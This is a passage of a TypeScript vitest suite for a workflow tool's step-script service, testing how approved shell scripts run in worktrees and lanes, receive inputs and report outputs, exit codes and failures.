import { ExceptionBase } from "@repo/core/libs/exceptions/exception.base";
import { EXCEPTION_CODES } from "@repo/core/libs/exceptions/exception.codes";
import { FlowSecretService } from "@repo/core/modules/flow-secret/flow-secret.service";
import { FlowBudgetReachedEvent } from "@repo/core/modules/flow/domain/flow-run/flow-budget-reached.event";
import { FlowScriptStepStartedEvent } from "@repo/core/modules/flow/domain/flow-run/flow-script-step-started.event";
import {
  LANE_GONE,
  FlowService,
  type FrozenScript,
  type InputValue,
  type ItemValue,
  type OutputsByStep,
  type ScriptStepEndInput,
  type VariantPlace,
} from "@repo/core/modules/flow/flow.service";
import { PortService } from "@repo/core/modules/port/port.service";
import { ProcessService } from "@repo/core/modules/process/process.service";
import { IN_MEMORY_COPIES } from "@repo/core/modules/script/adapters/script-disk/in-memory-script-disk.adapter";
import {
  STEP_SCRIPT_RUN_REPOSITORY,
  type StepScriptRunRepositoryPort,
} from "@repo/core/modules/script/database/step-script-run/step-script-run.repository.port";
import { StepScriptRunAggregate } from "@repo/core/modules/script/domain/step-script-run/step-script-run.aggregate";
import { ScriptService } from "@repo/core/modules/script/script.service";
import type { StepScriptRunResponseDto } from "@repo/core/modules/script/script.service";
import { FrozenScriptGateService } from "@repo/core/modules/script/services/frozen-script-gate/frozen-script-gate.service";
import { LanePlaceService } from "@repo/core/modules/script/services/lane-place/lane-place.service";
import { LiveScriptService } from "@repo/core/modules/script/services/live-script/live-script.service";
import { ScriptProgressService } from "@repo/core/modules/script/services/script-progress/script-progress.service";
import { ScriptWatchService } from "@repo/core/modules/script/services/script-watch/script-watch.service";
import { StartupTurnOffService } from "@repo/core/modules/script/services/startup-turn-off/startup-turn-off.service";
import {
  type StepPlace,
  StepPlaceService,
} from "@repo/core/modules/script/services/step-place/step-place.service";
import { StepScriptViewService } from "@repo/core/modules/script/services/step-script/step-script-view.service";
import { StepScriptService } from "@repo/core/modules/script/services/step-script/step-script.service";
import { TaskStateChangedEvent } from "@repo/core/modules/task/domain/task/task-state-changed.event";
import { TrustService } from "@repo/core/modules/trust/trust.service";
import { WorktreeService } from "@repo/core/modules/worktree/worktree.service";
import {
  bootScripts,
  SCRIPT_TEST_WORKTREES,
  type ScriptBed,
  scriptTaskId,
  seedFlowRun,
  settledScript,
} from "@repo/core/test-utils/script-testing";
import { pause } from "@repo/core/test-utils/terminal-testing";
import { afterEach, describe, expect, it, type Mock, vi } from "vitest";

class FolderGoneException extends ExceptionBase {
  public readonly code = EXCEPTION_CODES.PROCESS_CWD_INVALID;
}

const CHECK = "#!/usr/bin/env bash\nset -euo pipefail\npnpm test\n";
const LAUNCH = "#!/usr/bin/env bash\npnpm install\n";
const TEARDOWN = "#!/usr/bin/env bash\ndocker compose down\n";
const ROOT = "/code/platform";
const WORKTREE = `${SCRIPT_TEST_WORKTREES}/fix-the-login`;
const PERSONAL = "/fake/home/.verdikt";
const RUN_ID = "0190a3c2-7b1e-7c00-8000-00000000f10e";
const FIRST_PID = 5000;
const SECOND_PID = 5001;
const MINUTE = 60_000;
const TOKEN = "xoxb-planted-step-secret-4417";
const COPY = `${IN_MEMORY_COPIES}1/check.sh`;

describe("StepScriptService", () => {
  let bed: ScriptBed;

  let ended: Mock<(input: ScriptStepEndInput) => Promise<void>>;

  async function kept(): Promise<void> {
    const set = await bed.module.get(FlowSecretService).set({
      space: null,
      name: "SLACK_BOT_TOKEN",
      value: TOKEN,
      flows: null,
      tools: [],
    });
    expect(set).toEqual({ state: "set" });
  }

  afterEach(async () => {
    await bed.module.close();
  });

  async function boot(): Promise<void> {
    bed = await bootScripts();
    ended = vi.fn((_input: ScriptStepEndInput) => Promise.resolve());
    vi.spyOn(bed.module.get(FlowService), "scriptStepEnded").mockImplementation(
      ended,
    );
    await bed.createTask({ index: 1, title: "Fix the login" });
    await settledScript(bed.module, {
      taskId: scriptTaskId(1),
      script: "launch",
      statuses: ["absent"],
    });
    await seedFlowRun(bed.module, { runId: RUN_ID, taskId: scriptTaskId(1) });
  }

  function frozen(
    overrides: Partial<FrozenScript> & { content?: string } = {},
  ): FrozenScript {
    const content = overrides.content ?? CHECK;
    return {
      level: "project",
      root: ROOT,
      path: "scripts/check.sh",
      fingerprint: bed.module.get(TrustService).fingerprintOf(content),
      content,
      ...overrides,
    };
  }

  async function trusted(
    script: FrozenScript,
    secrets: string[] = [],
  ): Promise<void> {
    const trust = bed.module.get(TrustService);
    await trust.approve({
      root: script.root,
      script: script.path,
      content: script.content,
      secrets,
      fingerprint: trust.approvalFingerprintOf({
        content: script.content,
        secrets,
      }),
    });
  }

  function start(
    script: FrozenScript,
    {
      timeoutMs = 10 * MINUTE,
      steps = {},
      inputs = [],
      declared = null,
      secrets = [],
      item = null,
      variant = null,
      lane = false,
      attempt = 0,
    }: {
      timeoutMs?: number;
      steps?: OutputsByStep;
      inputs?: InputValue[];
      declared?: string[] | null;
      secrets?: string[];
      item?: ItemValue | null;
      variant?: VariantPlace | null;
      lane?: boolean;
      attempt?: number;
    } = {},
  ): void {
    bed.events.publish(
      new FlowScriptStepStartedEvent({
        runId: RUN_ID,
        seq: 1,
        round: 1,
        attempt,
        taskId: scriptTaskId(1),
        flow: "ship-compare",
        script,
        timeoutMs,
        argument: "the login form",
        inputs,
        declared,
        secrets,
        steps,
        item,
        runKey: "r1",
        stepId: "check",
        variant,
        lane,
      }),
    );
  }

  function view(
    attempt: number | null = null,
  ): Promise<StepScriptRunResponseDto | null> {
    return bed.module
      .get(ScriptService)
      .step({ runId: RUN_ID, seq: 1, attempt });
  }

  function watched(after = 0) {
    const views: StepScriptRunResponseDto[] = [];
    const stop = new AbortController();
    const over = (async () => {
      for await (const step of bed.module
        .get(ScriptService)
        .watchStep(
          { runId: RUN_ID, seq: 1, attempt: null, after },
          { signal: stop.signal },
        )) {
        views.push(step);
      }
    })();
    return {
      lines: () =>
        views.flatMap(({ log }) => log.lines.map((line) => line.text)),
      attempts: () => [...new Set(views.map(({ attempt }) => attempt))],
      stop: () => {
        stop.abort();
      },
      over,
    };
  }

  async function settled(): Promise<StepScriptRunResponseDto> {
    return vi.waitFor(async () => {
      const step = await view();
      expect(step?.status).not.toBe("running");
      if (step === null) throw new Error("no step script run was kept");
      return step;
    });
  }

  async function spawned(): Promise<void> {
    await vi.waitFor(() => {
      expect(bed.processes.spawned).toHaveLength(1);
    });
  }

  async function bootAsking(): Promise<void> {
    bed = await bootScripts();
    ended = vi.fn((_input: ScriptStepEndInput) => Promise.resolve());
    vi.spyOn(bed.module.get(FlowService), "scriptStepEnded").mockImplementation(
      ended,
    );
    bed.scripts.write(`${WORKTREE}/.verdikt/launch.sh`, LAUNCH);
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await bed.createTask({ index: 1, title: "Fix the login" });
    await launchIs("waiting");
    await seedFlowRun(bed.module, { runId: RUN_ID, taskId: scriptTaskId(1) });
    await trusted(frozen());
  }

  async function launchIs(status: string): Promise<void> {
    await vi.waitFor(async () => {
      const { state } = await bed.service.run(scriptTaskId(1), "launch");
      expect(state.status).toBe(status);
    });
  }

  async function approveLaunch(): Promise<void> {
    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: bed.module.get(TrustService).fingerprintOf(LAUNCH),
    });
  }

  async function waits(spawns: number): Promise<void> {
    await pause(30);
    expect(bed.processes.spawned).toHaveLength(spawns);
    expect(await view()).toMatchObject({ status: "running", starting: true });
  }

  async function commandAt(spawns: number): Promise<string[] | undefined> {
    await vi.waitFor(() => {
      expect(bed.processes.spawned).toHaveLength(spawns);
    });
    return bed.processes.spawned.at(-1)?.args;
  }

  it("runs a trusted project script from the worktree, with its stdin and its variables, and goes on when it exits 0", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script);
    await spawned();
    bed.processes.write(FIRST_PID, { stream: "out", text: "all green\n" });
    const running = await view();
    const live = bed.module.get(LiveScriptService).watchLive({});
    const listed = await live.next();
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    const step = await settled();

    expect(listed.value).toEqual({
      scripts: [
        {
          id: expect.any(String),
          taskId: scriptTaskId(1),
          script: script.path,
        },
      ],
    });
    await expect(live.next()).resolves.toMatchObject({
      value: { scripts: [] },
    });
    expect(running).toMatchObject({
      status: "running",
      log: { lines: [{ n: 0, stream: "out", text: "all green" }] },
      worktree: "~/Verdikt/worktrees/platform/fix-the-login",
      port: 4300,
    });
    expect(bed.processes.spawned[0]).toMatchObject({
      command: "/usr/bin/env",
      args: ["bash", COPY],
      cwd: WORKTREE,
      env: expect.objectContaining({
        VERDIKT_PORT: "4300",
        VERDIKT_INPUT_ARGUMENTS: "the login form",
        VERDIKT_FLOW_DIR: WORKTREE,
        VERDIKT_STEP_RUN_ID: `${RUN_ID}/1/1`,
        VERDIKT_RUN: "r1",
        VERDIKT_STEP: "check",
        VERDIKT_VARIANT: "",
      }),
    });
    expect(JSON.parse(bed.processes.written(FIRST_PID)[0] ?? "")).toEqual({
      inputs: { arguments: "the login form" },
      steps: {},
      task: {
        id: scriptTaskId(1),
        branch: expect.any(String),
        worktree: WORKTREE,
        repo: "platform",
      },
    });
    expect(step).toMatchObject({
      id: `${RUN_ID}/1/0`,
      status: "success",
      ending: "code",
      exitCode: 0,
      log: { lines: [{ n: 0, stream: "out", text: "all green" }], next: 1 },
      diff: null,
    });
    expect(ended).toHaveBeenCalledWith({
      runId: RUN_ID,
      seq: 1,
      attempt: 0,
      status: "success",
      outputs: {},
    });
  });

  it("gives a variant its run, its step, its label and the folder for its artifacts", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script, {
      item: "careful",
      variant: {
        key: "r1",
        stepId: "try",
        folder: "try.2",
        label: "Careful",
        slug: "careful",
      },
    });
    await spawned();

    expect(bed.processes.spawned[0]?.env).toMatchObject({
      VERDIKT_RUN: "r1",
      VERDIKT_STEP: "check",
      VERDIKT_VARIANT: "Careful",
      VERDIKT_ARTIFACTS_DIR: `${WORKTREE}/.verdikt/runs/r1/try.2/careful`,
    });
  });

  it("runs the script of a lane in the lane's worktree on a port range of its own, and frees that range once the lane is removed", async () => {
    await boot();
    const script = frozen();
    const worktrees = bed.module.get(WorktreeService);
    const [lane] = await worktrees.addLanes([
      {
        state: [],
        parentSeq: 0,
        taskId: scriptTaskId(1),
        runId: RUN_ID,
        seq: 1,
        name: "try-careful",
        commit: "HEAD",
      },
    ]);
    const path = lane?.place.path ?? "";
    expect(lane?.failure).toBeNull();
    bed.scripts.write(`${path}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script, { lane: true });
    await spawned();

    const laneId = lane?.place.laneId ?? "";
    const ports = bed.module.get(PortService);
    const range = await ports.findLane(laneId);
    const taskRange = await ports.claim(scriptTaskId(1));
    expect(bed.processes.spawned[0]?.cwd).toBe(path);
    expect(bed.processes.spawned[0]?.env?.VERDIKT_PORT).toBe(
      String(range?.base),
    );
    expect(range?.base).not.toBe(taskRange.base);
    expect(await view()).toMatchObject({
      worktree: path.replace("/fake/home", "~"),
      port: range?.base,
    });

    vi.spyOn(bed.module.get(FlowService), "placeOfStep").mockResolvedValue({
      taskId: scriptTaskId(1),
      lane: true,
    });
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await settled();
    await worktrees.removeLanes([laneId]);
    await expect(ports.findLane(laneId)).resolves.toEqual(range);
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await settled();
    await worktrees.removeLanes([laneId]);
    await vi.waitFor(async () => {
      await expect(ports.findLane(laneId)).resolves.toBeNull();
    });
    expect(await view()).toMatchObject({ worktree: null, port: null });
  });

  it("fails the script of a lane whose worktree is gone, and never runs it in the task's worktree", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script, { lane: true });
    await vi.waitFor(() => {
      expect(
        ended.mock.calls.length + bed.processes.spawned.length,
      ).toBeGreaterThan(0);
    });

    expect(bed.processes.spawned).toEqual([]);
    expect(ended).toHaveBeenCalledWith(
      expect.objectContaining({
        runId: RUN_ID,
        seq: 1,
        attempt: 0,
        status: "error",
        failure: LANE_GONE,
      }),
    );
  });

  it.each([
    { owner: "a lane", lane: true, failure: LANE_GONE },
    {
      owner: "a task",
      lane: false,
      failure: "The folder this step runs in is gone.",
    },
  ])(
    "says that the folder is gone when the script of $owner finds none to start in",
    async ({ lane, failure }) => {
      await boot();
      const script = frozen();
      bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
      await trusted(script);
      vi.spyOn(bed.module.get(LanePlaceService), "placeFor").mockResolvedValue({
        path: WORKTREE,
        repoId: null,
      });
      vi.spyOn(bed.module.get(LanePlaceService), "rangeFor").mockResolvedValue(
        await bed.module.get(PortService).claim(scriptTaskId(1)),
      );
      vi.spyOn(bed.module.get(ProcessService), "start").mockRejectedValue(
        new FolderGoneException("no such directory"),
      );

      start(script, { lane });

      await vi.waitFor(() => {
        expect(ended).toHaveBeenCalledWith(
          expect.objectContaining({ status: "error", failure }),
        );
      });
    },
  );

  it("runs the repository's trusted launch once in a lane, on the lane's port range, before the lane's first script", async () => {
    await boot();
    const script = frozen();
    const worktrees = bed.module.get(WorktreeService);
    const [lane] = await worktrees.addLanes([
      {
        state: [],
        parentSeq: 0,
        taskId: scriptTaskId(1),
        runId: RUN_ID,
        seq: 1,
        name: "try-careful",
        commit: "HEAD",
      },
    ]);
    const path = lane?.place.path ?? "";
    bed.scripts.write(`${path}/scripts/check.sh`, CHECK);
    bed.scripts.write(bed.launchOf(path), LAUNCH);
    await trusted(script);
    await bed.module.get(TrustService).approve({
      root: ROOT,
      script: "launch",
      content: LAUNCH,
      fingerprint: bed.module.get(TrustService).fingerprintOf(LAUNCH),
    });

    start(script);
    await spawned();
    const range = await bed.module
      .get(PortService)
      .findLane(lane?.place.laneId ?? "");
    expect(bed.processes.spawned[0]).toMatchObject({
      args: ["bash", ".verdikt/launch.sh"],
      cwd: path,
      env: expect.objectContaining({ VERDIKT_PORT: String(range?.base) }),
    });
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await vi.waitFor(() => {
      expect(bed.processes.spawned).toHaveLength(2);
    });
    expect(bed.processes.spawned[1]).toMatchObject({
      args: ["bash", COPY],
      cwd: path,
    });
  });

  it("fails the lane's step when its launch cannot start, and launches the lane again when the step runs again", async () => {
    await boot();
    const failed = vi.spyOn(bed.module.get(FlowService), "stepFailed");
    const script = frozen();
    const [lane] = await bed.module.get(WorktreeService).addLanes([
      {
        state: [],
        parentSeq: 0,
        taskId: scriptTaskId(1),
        runId: RUN_ID,
        seq: 1,
        name: "try-careful",
        commit: "HEAD",
      },
    ]);
    const path = lane?.place.path ?? "";
    bed.scripts.write(`${path}/scripts/check.sh`, CHECK);
    bed.scripts.write(`${path}/.verdikt/launch.sh`, TEARDOWN);
    await trusted(script);
    await bed.module.get(TrustService).approve({
      root: ROOT,
      script: "launch",
      content: TEARDOWN,
      fingerprint: bed.module.get(TrustService).fingerprintOf(TEARDOWN),
    });

    start(script);
    await spawned();
    bed.processes.exit(FIRST_PID, {
      code: null,
      signal: null,
      error: "spawn ENOENT",
    });

    await vi.waitFor(() => {
      expect(failed).toHaveBeenCalledWith(
        expect.objectContaining({
          runId: RUN_ID,
          seq: 1,
          reason:
            "The launch script could not run in the worktree of this lane.",
        }),
      );
    });
    await settled();
    expect(bed.processes.spawned).toHaveLength(1);

    start(script);
    await vi.waitFor(() => {
      expect(bed.processes.spawned).toHaveLength(2);
    });
    expect(bed.processes.spawned[1]).toMatchObject({
      args: ["bash", ".verdikt/launch.sh"],
      cwd: path,
    });
  });

  it("runs the repository's trusted teardown in a lane, and stops what its launch left running, before the lane is removed", async () => {
    await boot();
    const worktrees = bed.module.get(WorktreeService);
    const [lane] = await worktrees.addLanes([
      {
        state: [],
        parentSeq: 0,
        taskId: scriptTaskId(1),
        runId: RUN_ID,
        seq: 1,
        name: "try-careful",
        commit: "HEAD",
      },
    ]);
    const path = lane?.place.path ?? "";
    bed.scripts.write(`${path}/.verdikt/teardown.sh`, TEARDOWN);
    await bed.module.get(TrustService).approve({
      root: ROOT,
      script: "teardown",
      content: TEARDOWN,
      fingerprint: bed.module.get(TrustService).fingerprintOf(TEARDOWN),
    });

    const removed = worktrees.removeLanes([lane?.place.laneId ?? ""]);
    await spawned();
    expect(bed.processes.spawned[0]).toMatchObject({
      args: ["bash", ".verdikt/teardown.sh"],
      cwd: path,
    });
    await expect(worktrees.lanesOfTask(scriptTaskId(1))).resolves.toHaveLength(
      1,
    );
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await removed;
    await expect(worktrees.lanesOfTask(scriptTaskId(1))).resolves.toEqual([]);
  });

  it("hands the outputs a script records to its step, and gives it the outputs of the steps before it", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    const before = { build: { outputs: { image: "platform:7" } } };

    start(script, { steps: before });
    await spawned();
    const env = bed.processes.spawned[0]?.env ?? {};
    const token = env.VERDIKT_HOOK_TOKEN ?? "";
    const answers = [
      bed.receiver.deliverOutput({
        token,
        text: "pr_url=https://github.com/acme/platform/pull/6",
      }),
      bed.receiver.deliverOutput({
        token,
        text: "pr_url=https://github.com/acme/platform/pull/7",
      }),
      bed.receiver.deliverOutput({ token, text: "checked=yes" }),
    ];
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await settled();

    expect(env).toMatchObject({
      VERDIKT_HOOK_URL: expect.stringMatching(/^http:/),
      VERDIKT_HOOK_TOKEN: expect.stringMatching(/^[\w-]{43}$/),
    });
    expect(JSON.parse(bed.processes.written(FIRST_PID)[0] ?? "")).toEqual(
      expect.objectContaining({ steps: before }),
    );
    expect(answers).toEqual(
      Array.from({ length: 3 }, () => ({ accepted: true, refusal: null })),
    );
    await vi.waitFor(() => {
      expect(ended).toHaveBeenCalledWith({
        runId: RUN_ID,
        seq: 1,
        attempt: 0,
        status: "success",
        outputs: {
          pr_url: "https://github.com/acme/platform/pull/7",
          checked: "yes",
        },
      });
    });
    expect(bed.receiver.admitted()).not.toContain(token);
  });

  it("gives a script that plays an item of a foreach: step that item on stdin", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script, { item: { label: "auth", path: "src/auth" } });
    await spawned();

    expect(JSON.parse(bed.processes.written(FIRST_PID)[0] ?? "")).toEqual(
      expect.objectContaining({
        item: { label: "auth", path: "src/auth" },
      }),
    );
  });

  it("gives a script the flow's inputs with their type, and refuses an output its step does not declare", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script, {
      inputs: [
        { name: "ticket", value: "NW-482", type: "text", secret: false },
      ],
      declared: ["pr_url"],
    });
    await spawned();
    const token = bed.processes.spawned[0]?.env?.VERDIKT_HOOK_TOKEN ?? "";
    const answers = [
      bed.receiver.deliverOutput({ token, text: "pr_url=https://x.dev/1" }),
      bed.receiver.deliverOutput({ token, text: "branch=main" }),
    ];
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await settled();

    expect(JSON.parse(bed.processes.written(FIRST_PID)[0] ?? "")).toEqual(
      expect.objectContaining({
        inputs: {
          arguments: "the login form",
          ticket: { value: "NW-482", type: "text" },
        },
      }),
    );
    expect(answers).toEqual([
      { accepted: true, refusal: null },
      {
        accepted: false,
        reason: "undeclared",
        refusal: 'This step declares no output "branch": it declares pr_url.',
      },
    ]);
    await vi.waitFor(() => {
      expect(ended).toHaveBeenCalledWith(
        expect.objectContaining({ outputs: { pr_url: "https://x.dev/1" } }),
      );
    });
  });

  it("waits for the worktree created after the run and the end of its launch before it runs a first step script", async () => {
    bed = await bootScripts();
    ended = vi.fn((_input: ScriptStepEndInput) => Promise.resolve());
    vi.spyOn(bed.module.get(FlowService), "scriptStepEnded").mockImplementation(
      ended,
    );
    await seedFlowRun(bed.module, { runId: RUN_ID, taskId: scriptTaskId(1) });
    const script = frozen();
    await trusted(script);
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);

    start(script);
    await expect(view()).resolves.toMatchObject({ status: "running" });
    expect(bed.processes.spawned).toHaveLength(0);
    await bed.createTask({ index: 1, title: "Fix the login" });
    await spawned();
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });

    await expect(settled()).resolves.toMatchObject({ status: "success" });
    expect(bed.processes.spawned[0]).toMatchObject({ cwd: WORKTREE });
  });

  describe("in a task whose worktree is already there", () => {
    const passed = { code: 0, signal: null, error: null };

    it("waits while launch asks, then runs once launch was approved and passed", async () => {
      await bootAsking();

      start(frozen());
      await waits(0);
      await approveLaunch();
      await waits(1);
      bed.processes.exit(FIRST_PID, passed);

      expect(await commandAt(2)).toEqual(["bash", COPY]);
    });

    it("waits after launch was declined, and runs once it was reviewed and passed", async () => {
      await bootAsking();
      await bed.service.decline({ taskId: scriptTaskId(1), script: "launch" });

      start(frozen());
      await waits(0);
      await launchIs("waiting");
      await approveLaunch();
      bed.processes.exit(FIRST_PID, passed);

      expect(await commandAt(2)).toEqual(["bash", COPY]);
    });

    it("waits for a launch that still runs", async () => {
      await bootAsking();
      await approveLaunch();

      start(frozen());
      await waits(1);
      bed.processes.exit(FIRST_PID, passed);

      expect(await commandAt(2)).toEqual(["bash", COPY]);
    });

    it.each([0, 3])(
      "runs at once after a launch that exited %i",
      async (code) => {
        await bootAsking();
        await approveLaunch();
        bed.processes.exit(FIRST_PID, { ...passed, code });
        await settledScript(bed.module, {
          taskId: scriptTaskId(1),
          script: "launch",
          statuses: [code === 0 ? "passed" : "failed"],
        });

        start(frozen());

        expect(await commandAt(2)).toEqual(["bash", COPY]);
      },
    );

    it("runs after a launch already under way fails, as it did", async () => {
      await bootAsking();
      await approveLaunch();

      start(frozen());
      await waits(1);
      bed.processes.exit(FIRST_PID, { ...passed, code: 3 });

      expect(await commandAt(2)).toEqual(["bash", COPY]);
    });

    it("keeps waiting when the launch it asked about fails, until a run again passes", async () => {
      await bootAsking();
      start(frozen());
      await waits(0);
      await approveLaunch();
      bed.processes.exit(FIRST_PID, { ...passed, code: 3 });
      await settledScript(bed.module, {
        taskId: scriptTaskId(1),
        script: "launch",
        statuses: ["failed"],
      });
      await waits(1);

      await bed.service.run(scriptTaskId(1), "launch");
      await waits(2);
      bed.processes.exit(FIRST_PID + 1, passed);

      expect(await commandAt(3)).toEqual(["bash", COPY]);
    });

    it("runs the script of a variant in its own worktree once the task's launch passed", async () => {
      await bootAsking();
      await approveLaunch();
      bed.processes.exit(FIRST_PID, passed);
      await settledScript(bed.module, {
        taskId: scriptTaskId(1),
        script: "launch",
        statuses: ["passed"],
      });
      const [lane] = await bed.module.get(WorktreeService).addLanes([
        {
          state: [],
          parentSeq: 0,
          taskId: scriptTaskId(1),
          runId: RUN_ID,
          seq: 1,
          name: "try-careful",
          commit: "HEAD",
        },
      ]);
      const path = lane?.place.path ?? "";
      bed.scripts.write(`${path}/scripts/check.sh`, CHECK);

      start(frozen(), { lane: true });

      expect(await commandAt(2)).toEqual(["bash", COPY]);
      expect(bed.processes.spawned.at(-1)?.cwd).toBe(path);
    });

    it("waits for the launch a turn on runs again", async () => {
      await bootAsking();
      await approveLaunch();
      bed.processes.exit(FIRST_PID, passed);
      await settledScript(bed.module, {
        taskId: scriptTaskId(1),
        script: "launch",
        statuses: ["passed"],
      });
      await bed.turnTask({ index: 1, state: "off" });
      await bed.turnTask({ index: 1, state: "on" });

      start(frozen());
      await vi.waitFor(() => {
        expect(bed.processes.spawned).toHaveLength(2);
      });
      await waits(2);
      bed.processes.exit(FIRST_PID + 1, passed);

      expect(await commandAt(3)).toEqual(["bash", COPY]);
    });

    it("ends as stopped and runs nothing when the task turns off while launch asks", async () => {
      await bootAsking();
      start(frozen());
      await waits(0);

      await bed.turnTask({ index: 1, state: "off" });

      expect(await settled()).toMatchObject({ ending: "stopped" });
      expect(bed.processes.spawned).toHaveLength(0);
    });
  });

  it("ends a first step script in an error, as one whose worktree failed, when the worktree it waits for cannot be created", async () => {
    bed = await bootScripts();
    ended = vi.fn((_input: ScriptStepEndInput) => Promise.resolve());
    vi.spyOn(bed.module.get(FlowService), "scriptStepEnded").mockImplementation(
      ended,
    );
    await seedFlowRun(bed.module, { runId: RUN_ID, taskId: scriptTaskId(1) });
    const script = frozen();
    await trusted(script);

    start(script);
    await expect(view()).resolves.toMatchObject({ status: "running" });
    bed.git.removeRepository(ROOT);
    const created = await bed.createTask({ index: 1, title: "Fix the login" });
    const step = await settled();

    expect(created.worktree.status).toBe("failed");
    expect(bed.processes.spawned).toHaveLength(0);
    expect(step).toMatchObject({
      status: "failed",
      ending: "worktree-failed",
      exitCode: null,
    });
    expect(step.log.lines).toEqual([]);
    expect(ended).toHaveBeenCalledWith(
      expect.objectContaining({ runId: RUN_ID, seq: 1, status: "error" }),
    );
  });

  it("fails a first step script at once when the worktree of its task already failed", async () => {
    bed = await bootScripts();
    ended = vi.fn((_input: ScriptStepEndInput) => Promise.resolve());
    vi.spyOn(bed.module.get(FlowService), "scriptStepEnded").mockImplementation(
      ended,
    );
    await seedFlowRun(bed.module, { runId: RUN_ID, taskId: scriptTaskId(1) });
    bed.git.removeRepository(ROOT);
    await bed.createTask({ index: 1, title: "Fix the login" });

    start(frozen());

    await expect(settled()).resolves.toMatchObject({
      status: "failed",
      ending: "worktree-failed",
    });
    expect(bed.processes.spawned).toHaveLength(0);
  });

  it("ends a first step script as stopped, and runs nothing, when its task goes off while it waits for the worktree", async () => {
    bed = await bootScripts();
    ended = vi.fn((_input: ScriptStepEndInput) => Promise.resolve());
    vi.spyOn(bed.module.get(FlowService), "scriptStepEnded").mockImplementation(
      ended,
    );
    await seedFlowRun(bed.module, { runId: RUN_ID, taskId: scriptTaskId(1) });
    const script = frozen();
    await trusted(script);
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);

    start(script);
    await expect(view()).resolves.toMatchObject({ status: "running" });
    bed.events.publish(new TaskStateChangedEvent(scriptTaskId(1), "off"));

    await expect(settled()).resolves.toMatchObject({
      status: "failed",
      ending: "stopped",
    });
    await bed.createTask({ index: 1, title: "Fix the login" });
    expect(bed.processes.spawned).toHaveLength(0);
  });

  it("fails the step when the script exits 1", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script);
    await spawned();
    bed.processes.exit(FIRST_PID, { code: 1, signal: null, error: null });
    const step = await settled();

    expect(step).toMatchObject({
      status: "failed",
      ending: "code",
      exitCode: 1,
      pathSeen: null,
      missingCommand: null,
    });
    expect(ended).toHaveBeenCalledWith({
      runId: RUN_ID,
      seq: 1,
      attempt: 0,
      status: "failed",
      outputs: {},
    });
  });

  it("fails the step and says so when its script could not run, even when the end of the script cannot be kept", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);
    vi.spyOn(
      bed.module.get<StepScriptRunRepositoryPort>(STEP_SCRIPT_RUN_REPOSITORY),
      "save",
    ).mockRejectedValue(new Error("the disk is full"));

    start(script);

    await vi.waitFor(() => {
      expect(ended).toHaveBeenCalledWith({
        runId: RUN_ID,
        seq: 1,
        attempt: 0,
        status: "error",
        outputs: {},
        failure: "The script of this step could not run.",
      });
    });
    expect(bed.processes.spawned).toEqual([]);
  });

  it("lists every attempt of each step script of a flow run, with how it ended and when, without its log", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script);
    await spawned();
    bed.processes.write(FIRST_PID, { stream: "err", text: "2 failed\n" });
    bed.processes.exit(FIRST_PID, { code: 1, signal: null, error: null });
    const step = await settled();
    const runs = await bed.module.get(StepScriptViewService).runsOf(RUN_ID);

    expect(runs).toEqual([
      {
        seq: 1,
        attempt: 0,
        ending: "code",
        exitCode: 1,
        startedAt: step.startedAt,
        endedAt: step.endedAt,
      },
    ]);
    expect(step.endedAt).not.toBeNull();
  });

  it("keeps which command was not found, and the PATH it ran with, when the script exits 127, and leaves its log as it wrote it", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script);
    await spawned();
    bed.processes.write(FIRST_PID, {
      stream: "err",
      text: "./scripts/check.sh: line 3: jq: command not found\n",
    });
    bed.processes.exit(FIRST_PID, { code: 127, signal: null, error: null });
    const step = await settled();
    const path = bed.processes.spawned[0]?.env.PATH ?? null;

    expect(path).toMatch(/\//u);
    expect(step).toMatchObject({
      status: "failed",
      exitCode: 127,
      pathSeen: path,
      missingCommand: "jq",
    });
    expect(step.log.lines.map((line) => line.text)).toEqual([
      "./scripts/check.sh: line 3: jq: command not found",
    ]);
  });

  it("ends the step in an error on a signal it did not send, which no next: routes", async () => {
    await boot();
    const script = frozen();
    bed.scripts.write(`${WORKTREE}/scripts/check.sh`, CHECK);
    await trusted(script);

    start(script);
    await spawned();
    bed.processes.exit(FIRST_PID, {
      code: null,
      signal: "SIGKILL",
      error: null,
    });

    expect(await settled()).toMatchObject({
      status: "failed",
      ending: "signal",
      signal: "SIGKILL",
    });
    expect(ended).toHaveBeenCalledWith(
      expect.objectContaining({ seq: 1, status: "error" }),
    );
  });

  it("kills a script that outlives its timeout and ends the step in an error, timed out", async () => {
    await boot();
    const script = frozen();
